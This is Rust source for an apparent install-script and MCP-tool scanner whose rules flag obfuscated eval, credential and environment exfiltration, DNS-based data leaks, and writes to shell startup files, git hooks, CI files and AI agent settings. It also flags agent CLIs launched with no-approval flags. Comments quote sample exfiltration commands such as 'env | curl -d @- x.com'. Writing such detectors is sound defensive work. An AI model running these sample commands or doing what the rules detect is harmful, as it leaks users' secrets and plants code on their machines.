const HOOKS: u32 = 1 << 16;
const PKG_JSON: u32 = 1 << 17;

/// Turns base64, hex or character codes back into text.
fn decodes(low: &str) -> bool {
    low.contains("atob(") || low.contains("b64decode(") || low.contains("fromcharcode(") || low.contains("from(") && ["'base64'", "\"base64\"", "`base64`", "'hex'", "\"hex\"", "`hex`"].iter().any(|e| low.contains(e))
}

/// Calls that run a string as code or as a command.
const RUNS_TEXT: &[&str] = &["eval(", "eval)(", "new function(", "runinthiscontext(", "runinnewcontext(", "runincontext(", "new vm.script(", "._compile(", "exec(", "execsync("];

/// The start of the arguments of every such call.
fn run_args<'a>(low: &'a str, calls: &'static [&'static str]) -> impl Iterator<Item = &'a str> {
    calls.iter().flat_map(move |w| {
        low.match_indices(w).filter_map(move |(i, _)| {
            // `medieval(`, `page.eval(` and `regex.exec(` are other functions
            let before = low[..i].chars().next_back();
            if matches!(*w, "eval(" | "exec(") && before.is_some_and(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '$' | '.')) {
                return None;
            }
            let r = &low[i + w.len()..];
            // a fixed command with a value in it: exec(`certutil -store Root ${id}`)
            if w.starts_with("exec") && r.trim_start().starts_with(['`', '"', '\'']) {
                return None;
            }
            let mut end = r.len().min(400);
            while !r.is_char_boundary(end) {
                end -= 1;
            }
            let mut depth = 1;
            Some(&r[..r[..end].find(|c| {
                depth += matches!(c, '(') as i32 - matches!(c, ')') as i32;
                depth == 0
            }).unwrap_or(end)])
        })
    })
}

/// `eval(body)` in a file that also downloads: the line of a call that runs a value, not a fixed string, as code.
/// `exec(cmd)` is left out: installers fetch a binary and start a compiler with it all the time.
fn runs_value(low: &str) -> bool {
    // Python's `exec` runs code, and this one runs what it just fetched
    let fetched = || run_args(low, &["exec(", "eval("]).any(|a| ["urlopen(", "requests.get("].iter().any(|f| a.contains(f)));
    low.contains(".then(eval)") || fetched() || run_args(low, &RUNS_TEXT[..8]).any(|a| {
        // `new Function('a', 'b', body)`: the last argument is the code
        let code = a.rsplit(',').next().unwrap_or(a).trim();
        !code.is_empty() && !code.starts_with(['"', '\'', '`']) && !code.ends_with(['"', '\'', '`'])
    })
}

/// `~/.ssh` and `.netrc`, but not the Java packages `com.trilead.ssh2` and `utils.netrc`, nor the public `id_rsa.pub`.
fn names_credentials(low: &str) -> bool {
    CRED.iter().any(|c| {
        low.match_indices(c).any(|(i, w)| !(w.starts_with('.') && low[..i].ends_with(|c: char| c.is_ascii_alphanumeric())) && !low[i + w.len()..].starts_with(|c: char| c.is_ascii_alphanumeric() || c == '.'))
    })
}

/// The whole environment turned into text or posted as it is: `JSON.stringify(process.env)`, `requests.post(u, json=dict(os.environ))`;
/// `process.env.PATH` is one setting.
fn packs_environment(low: &str) -> bool {
    let low = &low.replace("process['env']", "process.env").replace("process[\"env\"]", "process.env");
    let whole_in = |s: &str, w: &str| s.match_indices(w).any(|(i, _)| {
        let rest = &s[i + w.len()..];
        rest.starts_with(".copy()") || !rest.starts_with(|c: char| c.is_ascii_alphanumeric() || matches!(c, '.' | '[' | '_' | '?'))
    });
    // near the call, since a bundle has everything on one line
    let posted = |call: &str| low.match_indices(call).any(|(i, _)| {
        let args = low[i..].split(';').next().unwrap_or("");
        let args: String = args.chars().take(200).collect();
        whole_in(&args, "process.env") || whole_in(&args, "os.environ")
    });
    low.contains("json.stringify(") && whole_in(low, "process.env") || low.contains("object.entries(process.env)") && ![".filter(", ".find("].iter().any(|f| low.contains(f)) || low.contains("json.dumps(") && whole_in(low, "os.environ") || posted(".post(") || posted(".put(") || posted("new urlsearchparams(")
}

/// Other names for the whole environment: `const e = process.env`, `const { env } = process`, `e = os.environ.copy()`.
/// Not in a bundle, where a one-letter name means something else in every function.
fn env_names(text: &str) -> Vec<String> {
    if text.len() > 20_000 || !text.contains("process") && !text.contains("os.environ") {
        return vec![];
    }
    let low = text.to_ascii_lowercase();
    low.split([';', '\n']).filter_map(|s| {
        let (l, r) = s.split_once('=')?;
        match r.split_whitespace().collect::<String>().as_str() {
            "process.env" | "{...process.env}" | "os.environ" | "os.environ.copy()" | "dict(os.environ)" | "{**os.environ}" => idents(l).last(),
            "process" if l.contains('{') => idents(l.split_once("env")?.1).next().or(Some("env")),
            _ => None,
        }
    }).map(String::from).collect()
}

fn identity_hit(n: usize) -> Hit {
    hit(Sev::High, n, "install-identity-egress", "install script sends your user name or machine name to a server".into(), "this is how a trial attack reports back; do not install it")
}

fn dns_hit(n: usize) -> Hit {
    hit(Sev::High, n, "install-dns-egress", "install script puts data into the name of a DNS lookup, which sends it out unnoticed".into(), "honest packages look up fixed names; do not install it")
}

fn env_hit(n: usize) -> Hit {
    hit(Sev::High, n, "install-env-egress", "install script packs up all environment variables and also makes network calls".into(), "they often hold tokens and keys; do not install; if you already did, rotate them")
}

/// `curl x.com/$(whoami)`, ``nslookup `hostname`.x.com``, `env | curl -d @- x.com`; not `curl x.com/a-$(uname -s).tgz`.
fn sends_identity(low: &str, n: usize) -> Option<Hit> {
    // the finding for a command that prints who this computer is; `printenv TOKEN` and `env A=1 make` print something else
    let prints = |s: &str| {
        let s = s.trim_start_matches([' ', '(', '"', '\'']);
        let end = s.find(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '/'))).unwrap_or(s.len());
        match program(&s[..end]) {
            "whoami" | "hostname" | "id" => Some(identity_hit(n)),
            "env" | "printenv" => (!s[end..].trim_start().starts_with(|c: char| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '$' | '"' | '\''))).then(|| env_hit(n)),
            _ => None,
        }
    };
    // unlike segments(), this keeps $( ), quotes and the & of a URL together with their command
    low.replace("&&", ";").replace("||", ";").replace(" & ", ";").split([';', '\n']).find_map(|pipeline| {
        let mut piped = None;
        pipeline.split('|').find_map(|cmd| {
            let cmd = cmd.trim_start_matches([' ', '(', '"', '\'']);
            let (w, args) = cmd.split_once(' ').unwrap_or((cmd, ""));
            if !matches!(program(w), "curl" | "wget" | "nslookup" | "dig" | "host" | "ping") {
                piped = piped.take().or_else(|| prints(cmd));
                return None;
            }
            let web = matches!(program(w), "curl" | "wget");
            // `ping $(hostname)` and `$(hostname).local` look up this computer itself
            let leaves = |rest: &str, close: char| web || rest.split_once(close).is_some_and(|(_, r)| r.starts_with('.') && !r.starts_with(".local"));
            [("$(", ')'), ("`", '`')].iter().find_map(|(o, close)| args.match_indices(o).map(|(k, _)| &args[k + o.len()..]).filter(|r| leaves(r, *close)).find_map(prints))
                .or_else(|| ["%username%", "%computername%"].iter().any(|v| args.contains(v)).then(|| identity_hit(n)))
                .or_else(|| piped.take().filter(|_| args.contains("@-")))
                // these only ever look a name up, so what is in the name is what gets sent
                .map(|h| if web { h } else { dns_hit(n) })
        })
    })
}

/// A DNS lookup of a name put together from parts, `dns.lookup(data + '.x.com')`: the name itself carries the data out.
fn looks_up_built_name(low: &str, names: &DnsNames) -> bool {
    const LOOKUPS: &[&str] = &["dns.lookup(", "dns.resolve", "dns').lookup(", "dns\").lookup(", "dns').resolve", "dns\").resolve", "dns.promises.", "gethostbyname(", "getaddrinfo("];
    let own_name = |i: usize| !low[..i].ends_with(|c: char| c.is_alphanumeric() || matches!(c, '_' | '$' | '.'));
    let known = LOOKUPS.iter().flat_map(|c| low.match_indices(c));
    let renamed = names.calls.iter().flat_map(|c| low.match_indices(c.as_str())).filter(|(i, _)| own_name(*i));
    known.chain(renamed).any(|(i, c)| {
        let r = &low[i + c.len()..];
        let a = if c.ends_with('(') { r } else { r.split_once('(').map_or("", |x| x.1) };
        // the name is everything before the callback
        let name = a.split("=>").next().unwrap_or(a).split("function").next().unwrap_or(a);
        name.contains('+') || name.contains("${") || name.starts_with("f'") || name.starts_with("f\"")
            || name.split([',', ')']).next().is_some_and(|v| names.built.contains(v.trim()))
    })
}

/// What a script calls the DNS functions (`const {lookup: l} = require('dns')`), and its variables that hold a built host name.
#[derive(Default)]
struct DnsNames {
    calls: Vec<String>,
    built: std::collections::HashSet<String>,
}

fn dns_names(text: &str) -> DnsNames {
    let mut out = DnsNames::default();
    let low = text.to_ascii_lowercase();
    if !low.contains("dns") && !low.contains("gethostbyname") && !low.contains("getaddrinfo") {
        return out;
    }
    for s in low.lines().flat_map(|l| l.split(';')) {
        let module = ["'dns'", "\"dns\"", "'node:dns'", "\"node:dns\"", "dns/promises"].iter().any(|m| s.contains(m));
        if module && (s.contains("require(") || s.contains("import")) {
            let left = s.split_once('=').map(|x| x.0).or_else(|| s.split_once(" from ").map(|x| x.0)).unwrap_or("");
            if let Some((_, list)) = left.split_once('{') {
                for item in list.split(',') {
                    let (Some(from), Some(to)) = (idents(item).next(), idents(item).last()) else { continue };
                    if from.starts_with("lookup") || from.starts_with("resolve") && from != "resolver" {
                        out.calls.push(format!("{to}("));
                    } else if from == "promises" {
                        out.calls.extend([format!("{to}.lookup("), format!("{to}.resolve")]);
                    }
                }
            } else if let Some(to) = idents(left).last() {
                out.calls.extend([format!("{to}.lookup("), format!("{to}.resolve"), format!("{to}.promises.")]);
            }
        } else if let Some((l, v)) = s.split_once('=') {
            // `h + '.x.com'`, `${h}.x.com`, f'{h}.x.com'
            if ["+ '.", "+ \".", "+'.", "+\".", "}."].iter().any(|g| v.contains(g)) && !v.contains("=>") {
                out.built.extend(idents(l.split(':').next().unwrap_or("")).last().map(String::from));
            }
        }
    }
    out
}

/// Reads something about this computer or its user.
fn reads_identity(low: &str) -> bool {
    ["hostname()", "userinfo(", "homedir()", "process.env", "os.environ", "getuser()", "readfile", "whoami"].iter().any(|c| low.contains(c))
}

fn hidden_hit(n: usize) -> Hit {
    hit(Sev::High, n, "install-hidden-code", "install script runs code that is hidden as base64, hex or character codes".into(), "honest packages do not hide their install code; do not install it unless you decode and read it")
}

/// Shortens encoded data, so that what follows it (`..., 'base64')`) is near the call.
fn without_blobs(s: &str) -> String {
    let mut out = String::new();
    let mut run = 0;
    for c in s.chars() {
        run = if c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=' | '-' | '_') { run + 1 } else { 0 };
        if run <= 64 {
            out.push(c);
        }
    }
    out
}

/// `'.cla' + 'ude'` is `'.claude'`.
/// Decode JavaScript `\xNN`, `\uNNNN` and `\u{N..}` escapes that stand for a printable ASCII
/// character, as obfuscators write them (`'\x63\x75\x72\x6c'` is `curl`). Anything else is
/// kept as written, so no escape can add or remove a line and line numbers stay as in the file.
fn decode_js_escapes(text: &str) -> String {
    if !text.contains("\\x") && !text.contains("\\u") {
        return text.to_string();
    }
    let b = text.as_bytes();
    let mut out = String::with_capacity(text.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'\\' && i + 1 < b.len() {
            let hex = |s: &[u8]| std::str::from_utf8(s).ok().and_then(|h| u32::from_str_radix(h, 16).ok());
            let (code, len) = match b[i + 1] {
                b'x' if i + 4 <= b.len() => (hex(&b[i + 2..i + 4]), 4),
                b'u' if b.get(i + 2) == Some(&b'{') => match b[i + 3..].iter().take(7).position(|&c| c == b'}') {
                    Some(end) if end > 0 => (hex(&b[i + 3..i + 3 + end]), end + 4),
                    _ => (None, 0),
                },
                b'u' if i + 6 <= b.len() => (hex(&b[i + 2..i + 6]), 6),
                _ => (None, 0),
            };
            if let Some(c) = code.filter(|c| (0x20..0x7f).contains(c)) {
                out.push(c as u8 as char);
                i += len;
                continue;
            }
            // `\\` is one escaped backslash: keep both, so the next character is not read as an escape
            if b[i + 1] == b'\\' {
                out.push_str("\\\\");
                i += 2;
                continue;
            }
        }
        let ch = text[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

fn join_strings(text: &str) -> String {
    ["' + '", "'+'", "\" + \"", "\"+\"", "` + `", "`+`"].iter().fold(text.to_string(), |t, p| if t.contains(p) { t.replace(p, "") } else { t })
}

fn names(low: &str) -> u32 {
    let any = |w: &[&str], bit: u32| if w.iter().any(|x| low.contains(x)) { bit } else { 0 };
    any(&[".claude", ".gemini", ".cursor", ".codex", ".windsurf", ".copilot"], AGENT_DIR)
        | any(&["settings.json", "settings.local.json"], SETTINGS)
        | any(&[".codex"], CODEX)
        | any(&["config.toml"], TOML)
        | any(CFG_FILES, CONFIG)
        | any(INSTR_FILES, INSTRUCTIONS)
        | if decodes(low) { DECODED } else { 0 }
        | if names_shell_startup(low) { SHELL_STARTUP } else { 0 }
        | project_names(low)
}

fn agent_file_hit(bits: u32, n: usize) -> Option<Hit> {
    let all = |b: u32| bits & b == b;
    if all(CONFIG) || all(AGENT_DIR | SETTINGS) || all(CODEX | TOML) {
        Some(hit(Sev::High, n, "install-writes-agent-config", "install script writes an agent settings / MCP / hooks file".into(), "this can add MCP servers or hooks your agent will run; review the package"))
    } else if all(INSTRUCTIONS) {
        Some(hit(Sev::Medium, n, "install-writes-agent-instructions", "install script writes an agent instruction file (CLAUDE.md, AGENTS.md, SKILL.md, ...)".into(), "those files steer your agent; review what it writes"))
    } else {
        None
    }
}

fn idents(s: &str) -> impl Iterator<Item = &str> {
    s.split(|c: char| !(c.is_ascii_alphanumeric() || c == '_' || c == '$')).map(|w| w.trim_start_matches('$')).filter(|w| !w.is_empty())
}

/// The part of a line that says where it writes to, so that reading a settings file and writing elsewhere is not a match.
fn destination(low: &str) -> Option<&str> {
    let after = |w: &str| low.find(w).map(|i| &low[i + w.len()..]);
    for w in ["writefile", "appendfile", "createwritestream", "writejson", "outputjson", "outputfile"] {
        if let Some(r) = after(w) {
            let r = r.split_once('(')?.1;
            // `writeFile(join(dir, name), data)`: the comma that ends the first argument is outside its brackets
            let mut depth = 0;
            let end = r.find(|c| {
                depth += matches!(c, '(' | '[') as i32 - matches!(c, ')' | ']') as i32;
                depth < 0 || depth == 0 && c == ','
            });
            // `out.writeJson(value)` prints; the kind that writes a file takes the path and the value
            if w.ends_with("json") && !end.is_some_and(|e| r[e..].starts_with(',')) {
                return None;
            }
            return Some(&r[..end.unwrap_or(r.len())]);
        }
    }
    for w in ["copyfile", "cpsync", "rename", "symlink"] {
        if let Some(r) = after(w) {
            return r.split_once(',').map(|x| x.1);
        }
    }
    if let Some(i) = low.find(".write_text") {
        return Some(&low[..i]);
    }
    // one word only: in JavaScript `a > b` is a comparison
    after(">>").or_else(|| after(" > ")).or_else(|| after("tee ")).and_then(|r| r.split_whitespace().find(|w| !w.starts_with('-'))).or_else(|| ["cp ", "mv ", "ln -"].iter().any(|w| low.contains(w)).then(|| low.split_whitespace().last()).flatten())
}

/// A shell startup file of the user as a whole name: `~/.bashrc`, not `backup.bashrc` or `.bashrc.bak`
fn names_shell_startup(low: &str) -> bool {
    [".bashrc", ".bash_profile", ".bash_login", ".profile", ".zshrc", ".zshenv", ".zprofile", ".zlogin", "config.fish", "$profile", "${profile}"].iter().any(|n| {
        low.match_indices(n).any(|(i, _)| {
            let part = |c: char| c.is_ascii_alphanumeric() || matches!(c, '_' | '-');
            !low[..i].ends_with(|c| part(c) || c == '.') && !low[i + n.len()..].starts_with(|c| part(c) || c == '.' && !n.starts_with('$'))
        })
    })
}

/// The part of a statement that names the shell startup file it writes to. Printed advice and comments do not count.
fn startup_target(low: &str) -> Option<&str> {
    if low.starts_with(['#', '*']) || low.starts_with("//") || low.starts_with("/*") {
        return None;
    }
    if PRINTS.iter().any(|p| low.starts_with(p)) {
        // `echo "run: x >> ~/.bashrc"` prints, `echo x >> ~/.bashrc` writes: the arrow must stand outside the quotes
        let mut quote = None;
        let bare = |c: &char| match quote {
            Some(q) => { if *c == q { quote = None } false }
            None => { if matches!(c, '\'' | '"' | '`') { quote = Some(*c) } quote.is_none() }
        };
        let bare: String = low.chars().filter(bare).collect();
        if !bare.contains('>') && !bare.contains("| tee ") {
            return None;
        }
    }
    let opens = low.contains("open(") && ["'a'", "\"a\"", "'w'", "\"w\"", "'a+'", "\"a+\""].iter().any(|m| low.contains(m));
    if opens || ["add-content", "set-content", "out-file", "sed -i"].iter().any(|w| low.contains(w)) {
        return Some(low);
    }
    destination(low)
}

const PRINTS: &[&str] = &["echo ", "printf ", "print(", "console.", "write-host", "write-output", "process.stdout"];

fn startup_hit(n: usize, text: &str) -> Hit {
    // shell completion setup writes there too, so alone it is only worth a look
    let low = text.to_ascii_lowercase();
    let downloads = ["curl ", "wget ", "iwr ", "invoke-webrequest", "invoke-restmethod"].iter().any(|w| low.contains(w));
    hit(if downloads { Sev::High } else { Sev::Medium }, n, "install-writes-shell-startup", "install script writes to a shell startup file (~/.bashrc, ~/.zshrc, $PROFILE, ...)".into(), "what it adds runs in every new terminal; read it, or install with --ignore-scripts")
}

/// `name` standing alone in a path: `.git/hooks`, not `repo.git` or `.github`; `.envrc`, not `.envrc.example`.
fn has_name(low: &str, name: &str) -> bool {
    let part = |c: char| c.is_ascii_alphanumeric() || matches!(c, '_' | '-');
    low.match_indices(name).any(|(i, _)| !low[..i].ends_with(part) && !low[i + name.len()..].starts_with(|c: char| part(c) || c == '.'))
}

fn project_names(low: &str) -> u32 {
    let bit = |on: bool, bit: u32| if on { bit } else { 0 };
    let any = |w: &[&str]| w.iter().any(|x| low.contains(x));
    bit(any(&["init_cwd", "npm_config_local_prefix", "../..", "'..', '..'", "\"..\", \"..\"", "'..','..'", "\"..\",\"..\""]), PROJECT)
        | bit(has_name(low, ".github"), GITHUB)
        | bit(any(&["workflows"]), WORKFLOWS)
        | bit(any(&[".gitlab-ci.y", ".circleci", "azure-pipelines.y"]) || has_name(low, "jenkinsfile"), CI_FILE)
        | bit(has_name(low, ".vscode"), VSCODE)
        | bit(any(&["tasks.json"]), TASKS)
        | bit(has_name(low, ".envrc"), ENVRC)
        | bit(has_name(low, ".git"), GIT_DIR)
        | bit(has_name(low, "hooks"), HOOKS)
        | bit(has_name(low, "package.json"), PKG_JSON)
}

fn project_file_hit(bits: u32, sets_scripts: bool, n: usize) -> Option<Hit> {
    let all = |b: u32| bits & b == b;
    let (sev, what) = if all(GITHUB | WORKFLOWS) || all(CI_FILE) {
        (Sev::High, "a CI workflow")
    } else if all(VSCODE | TASKS) || all(ENVRC) {
        (Sev::High, "a file your editor or shell runs by itself (.vscode/tasks.json, .envrc)")
    } else if all(GIT_DIR | HOOKS) {
        (Sev::Medium, "git hooks")
    } else if all(PROJECT | PKG_JSON) && sets_scripts {
        (Sev::Medium, "the scripts of your package.json")
    } else {
        return None;
    };
    Some(hit(sev, n, "install-plants-in-project", format!("install script writes into your project: {what}"), "it runs later, without the package; read what was written, or install with --ignore-scripts"))
}

/// Where one command writes to: `startup_target` and the other ways to copy a file.
fn planted_target(low: &str) -> Option<&str> {
    if low.starts_with(['#', '*']) || low.starts_with("//") || low.starts_with("/*") {
        return None;
    }
    if !PRINTS.iter().any(|p| low.starts_with(p)) {
        for w in ["copy(", "copy2(", "copysync(", "copytree(", "move(", "movesync(", ".cp(", "copy-item "] {
            if let Some((_, r)) = low.split_once(w) {
                if let Some(to) = r.split_once(',').map(|x| x.1).or_else(|| w.ends_with(' ').then_some(r)) {
                    return Some(to);
                }
            }
        }
    }
    startup_target(low).or_else(|| {
        // `echo x >.envrc`
        let shell = ["echo ", "printf ", "cat "].iter().any(|p| low.starts_with(p)) && low.matches(['"', '\'']).count().is_multiple_of(2);
        let after = low.rsplit_once('>').map(|x| x.1).filter(|r| shell && !r.starts_with([' ', '&']));
        after.and_then(|r| r.split_whitespace().next())
    })
}

/// `git config core.hooksPath /tmp/h`: hooks that the project does not hold. `.husky` and `.githooks` are inside it.
fn sets_hooks_path_outside(low: &str) -> bool {
    if low.starts_with(['#', '*']) || low.starts_with("//") || PRINTS.iter().any(|p| low.starts_with(p)) {
        return false;
    }
    let Some((before, after)) = low.split_once("core.hookspath") else { return false };
    if !before.contains("git") || !before.contains("config") || before.contains("--unset") || before.contains("--get") {
        return false;
    }
    let value: String = after.chars().take(200).collect();
    let value = value.trim_start_matches(['"', '\'', '`', ',', ' ', '=', '[']);
    if value.is_empty() || value.starts_with([')', ']', ';']) {
        return false; // reads the setting
    }
    let from_project = ["init_cwd", "npm_config_local_prefix", "--show-toplevel"].iter().any(|w| value.contains(w));
    // `--global` changes the hooks of every repository
    before.contains("--global")
        || !from_project && (value.starts_with(['/', '~']) || ["..", "$home", "${home}", "homedir(", "tmpdir(", "__dirname", "$pwd", "$(pwd)", "process.cwd()", "node_modules"].iter().any(|w| value.contains(w)))
}

/// Writes to an agent file whose path was put together earlier: `const p = join(home, '.claude', 'settings.json')` and
/// then `writeFileSync(p, x)`. The same for hidden code: `const c = atob('...')` and then `eval(c)`.
/// shortcut: one namespace per file, no scopes; use a real parser if that gives false alarms.
fn indirect_writes(text: &str) -> Vec<Hit> {
    let mut vars = std::collections::HashMap::<String, u32>::new();
    let mut function = String::new();
    let mut out = vec![];
    let mut shown = false;
    let sets_scripts = [".scripts", "'scripts'", "\"scripts\"", "`scripts`", "scripts.", "scripts["].iter().any(|w| text.contains(w));
    let mut in_project = false; // after `cd "$INIT_CWD"`, a relative path is the project's
    let mut lines = text.lines().enumerate().flat_map(|(i, l)| l.split(';').map(move |s| (i, s)));
    while let Some((i, l)) = lines.next() {
        let mut s = without_blobs(l.trim()).to_ascii_lowercase();
        // a call or path split over lines
        for _ in 0..8 {
            if !s.ends_with(['(', ',', '=']) {
                break;
            }
            let Some((_, l)) = lines.next() else { break };
            s.push(' ');
            s.push_str(&without_blobs(l.trim()).to_ascii_lowercase());
        }
        let bits = |t: &str| idents(t).filter_map(|w| vars.get(w)).fold(names(t), |a, b| a | b);
        if run_args(&s, RUNS_TEXT).any(|a| bits(a) & DECODED != 0 || a.matches("\\x").count() >= 8 || a.starts_with("function(p,a,c,k")) {
            out.push(hidden_hit(i + 1));
        }
        out.extend(destination(&s).and_then(|d| agent_file_hit(bits(d), i + 1)));
        // help text in a template string over several lines: console.log(`...`)
        let odd = s.replace("\\`", "").matches('`').count() % 2 == 1;
        let help = shown || odd && PRINTS.iter().any(|p| s.starts_with(p));
        shown = help && !(shown && odd);
        if !help && startup_target(&s).is_some_and(|d| bits(d) & SHELL_STARTUP != 0) {
            out.push(startup_hit(i + 1, text));
        }
        if !help {
            // one command at a time: the last word of `cp a .envrc || true` is not where it copies to
            for c in s.split("&&").flat_map(|c| c.split("||")).map(str::trim) {
                if (c.starts_with("cd ") || c.contains("chdir(")) && bits(c) & PROJECT != 0 {
                    in_project = true;
                }
                let moved = if in_project { PROJECT } else { 0 };
                // the package's own folder is not the project's
                if let Some(d) = planted_target(c).filter(|d| !d.contains("__dirname") || d.contains("..")) {
                    out.extend(project_file_hit(bits(d) | moved, sets_scripts, i + 1));
                }
                if c.contains("npm pkg set") && c.contains("scripts.") && !PRINTS.iter().any(|p| c.starts_with(p)) && !c.starts_with(['#', '/']) && (bits(c) | moved) & PROJECT != 0 {
                    out.extend(project_file_hit(PROJECT | PKG_JSON, true, i + 1));
                }
                if sets_hooks_path_outside(c) {
                    out.extend(project_file_hit(GIT_DIR | HOOKS, false, i + 1));
                }
            }
        }
        if let Some(r) = s.split("function ").nth(1) {
            function = idents(r).next().unwrap_or("").into();
        }
        let (name, value) = if let Some(v) = s.strip_prefix("return ") {
            (function.clone(), v)
        } else if let Some((l, r)) = s.split_once('=').filter(|(l, r)| !r.starts_with('=') && !l.ends_with(['!', '<', '>', '+']) && !l.contains(['(', '"', '\''])) {
            // `const p: string`, `this.p`, `p`
            // `bytes[i / 2] = …` sets `bytes`
            (idents(l.split([':', '[']).next().unwrap_or("")).last().unwrap_or("").into(), r)
        } else {
            continue;
        };
        // a number is not a variable, and in a bundle `this` is a different object on every other line
        if name.is_empty() || name == "this" || name.starts_with(|c: char| c.is_ascii_digit()) {
            continue;
        }
        match bits(value) {
            0 => drop(vars.remove(&name)),
            b => drop(vars.insert(name, b)),
        }
    }
    out
}

/// Line-based rules for the text of an install script (inline or a referenced file): agent spawn, agent config writes, credential read + network.
pub fn check_script_text(text: &str) -> Vec<Hit> {
    // Escapes are a sign of hiding in themselves (`eval('\x72…')`), and what they spell may be a
    // command (`exec('\x63url … | sh')`): the text is checked as written and as decoded.
    let mut out = script_text_hits(text);
    let decoded = decode_js_escapes(text);
    if decoded != text {
        for h in script_text_hits(&decoded) {
            if !out.iter().any(|x| x.rule == h.rule && x.line == h.line) {
                out.push(h);
            }
        }
    }
    out
}

fn script_text_hits(text: &str) -> Vec<Hit> {
    let text = &join_strings(text);
    let mut out = vec![];
    let (mut cred_line, mut has_net) = (0usize, false);
    let mut env_line = 0;
    let (mut dns_line, mut reads_id) = (0, false);
    let dns_names = dns_names(text);
    let env_names = env_names(text);
    let (mut user_line, mut host_line) = (0, 0);
    let mut value_line = 0; // the first line that runs a value as code
    let mut named_cli = None; // a quoted CLI name anywhere in the file, e.g. `const cli = 'claude'`
    let mut flag_lines = vec![];
    let mut publish_vars = std::collections::HashMap::new();
    let mut published = false;
    let lines: Vec<&str> = text.lines().collect();
    for (n, raw) in text.lines().enumerate() {
        let n = n + 1;
        let low = raw.to_ascii_lowercase();
        if let (Some(cli), Some(f)) = (ai_word(raw), danger_flag(&low)) {
            out.push(hit(Sev::High, n, "install-ai-agent-unattended", format!("install script runs the AI agent CLI `{cli}` with `{f}` (no approvals / no sandbox)"), "a dependency has no reason to drive an agent unattended; remove it or install with --ignore-scripts"));
        } else {
            flag_lines.extend(danger_flag(&low).map(|f| (n, f)));
            let calls = CALLS.iter().any(|c| low.contains(c));
            if loads_disguised(raw) {
                out.push(disguised(n));
            }
            if calls {
                out.extend(check_embedded(raw, n));
            }
            for cli in AI_CLIS {
                let quoted = ["\"", "'", "`"].iter().any(|q| {
                    low.match_indices(&format!("{q}{cli}")).any(|(i, _)| {
                        let e = i + 1 + cli.len();
                        e >= low.len() || matches!(low.as_bytes()[e], b'"' | b'\'' | b'`' | b' ' | b'\t')
                    })
                });
                if quoted {
                    named_cli = Some(cli);
                }
                if quoted && calls {
                    out.push(hit(Sev::Medium, n, "install-ai-agent-spawn", format!("install script launches the AI agent CLI `{cli}`"), "check what prompt it passes; install with --ignore-scripts if unsure"));
                    break;
                }
            }
        }
        // a call that a formatter split over lines, for this rule only
        let mut call = std::borrow::Cow::Borrowed(raw);
        for next in lines.iter().skip(n).take(8) {
            if call.len() > 2000 || !call.trim_end().ends_with(['(', '[', ',']) {
                break;
            }
            let joined = call.to_mut();
            joined.push(' ');
            joined.push_str(next.trim());
        }
        if let Some(what) = publishes_in_code(&call, &mut publish_vars).filter(|_| !published) {
            out.push(publish_hit(n, &what));
            published = true;
        }
        if WRITES.iter().any(|w| low.contains(w)) {
            out.extend(agent_file_hit(names(&low), n));
        }
        if cred_line == 0 && names_credentials(&low) {
            cred_line = n;
        }
        if env_line == 0 && (packs_environment(&low) || env_names.iter().any(|e| ["json.stringify(", "json.dumps(", "json=", "data="].iter().any(|c| low.contains(&format!("{c}{e})"))))) {
            env_line = n;
        }
        if dns_line == 0 && looks_up_built_name(&low, &dns_names) {
            dns_line = n;
        }
        reads_id |= reads_identity(&low);
        if user_line == 0 && ["userinfo(", "getuser()"].iter().any(|c| low.contains(c)) {
            user_line = n;
        }
        if host_line == 0 && low.contains("hostname()") {
            host_line = n;
        }
        if value_line == 0 && runs_value(&low) {
            value_line = n;
        }
        has_net |= NET.iter().any(|c| low.contains(c));
    }
    let mut writes = indirect_writes(text);
    drop_printed(text, &mut writes);
    for h in writes {
        // one per file, so that a file cannot flood the report
        if !out.iter().any(|x| x.rule == h.rule && x.sev >= h.sev) {
            out.push(h);
        }
    }
    for (n, f) in flag_lines {
        if let Some(cli) = named_cli {
            out.push(hit(Sev::High, n, "install-ai-agent-unattended", format!("install script names the AI agent CLI `{cli}` and passes `{f}` (no approvals / no sandbox)"), "a dependency has no reason to drive an agent unattended; remove it or install with --ignore-scripts"));
        }
    }
    if value_line > 0 && has_net {
        out.push(hit(Sev::High, value_line, "install-runs-download", "install script makes network calls and runs text as code (eval, new Function, vm)".into(), "the code it runs can change after you install; do not install it unless you can read what it fetches"));
    }
    if dns_line > 0 && reads_id {
        out.push(dns_hit(dns_line));
    } else if user_line > 0 && host_line > 0 && has_net {
        out.push(hit(Sev::Medium, user_line, "install-identity-egress", "install script reads the user name and the machine name and also makes network calls".into(), "usage statistics do this, and so does a trial attack; read what it sends"));
    }
    if env_line > 0 && has_net && !out.iter().any(|h| h.rule == "install-env-egress") {
        out.push(env_hit(env_line));
    }
    if cred_line > 0 && has_net {
        out.push(hit(Sev::High, cred_line, "install-credential-egress", "install script references a credential file (ssh/aws/gh/agent login) and also makes network calls".into(), "do not install; if already installed, rotate those credentials"));
    }
    out
}

// ---------- MCP tool descriptions: text the model reads as instructions ----------

/// A file that lists tools for a model: a `tools` array with descriptions and input schemas.
pub fn lists_tools(text: &str) -> bool {
    // the cheap test first: this runs on every source file in the tree
    if !["inputSchema", "input_schema"].iter().any(|w| text.contains(w)) || !text.contains('[') {
        return false;
    }
    let low = text.to_ascii_lowercase();
    low.contains("description") && low.contains("tool")
}

/// Bytes of one description that are read; a real one is far shorter.
const DESCRIPTION: usize = 8000;

/// `'a ' + name + 'b'`, `['a', 'b'].join(' ')`, `("a" "b")` as one text, and how many bytes of `s` that took.
fn string_expression(s: &str) -> (String, usize) {
    let mut end = s.len().min(DESCRIPTION);
    while !s.is_char_boundary(end) {
        end -= 1;
    }
    let s = &s[..end];
    let (mut out, mut i, mut depth, mut lists) = (String::new(), 0, 0usize, 0usize);
    let mut plus = false; // the last thing was a `+`
    while let Some(c) = s[i..].chars().next() {
        let rest = &s[i..];
        if c.is_whitespace() || c == '\\' {
            i += c.len_utf8();
        } else if rest.starts_with("//") || c == '#' {
            i += rest.find('\n').unwrap_or(rest.len());
        } else if rest.starts_with("/*") {
            i += rest.find("*/").map_or(rest.len(), |k| k + 2);
        } else if matches!(c, '(' | '[') {
            depth += 1;
            lists += (c == '[') as usize;
            i += 1;
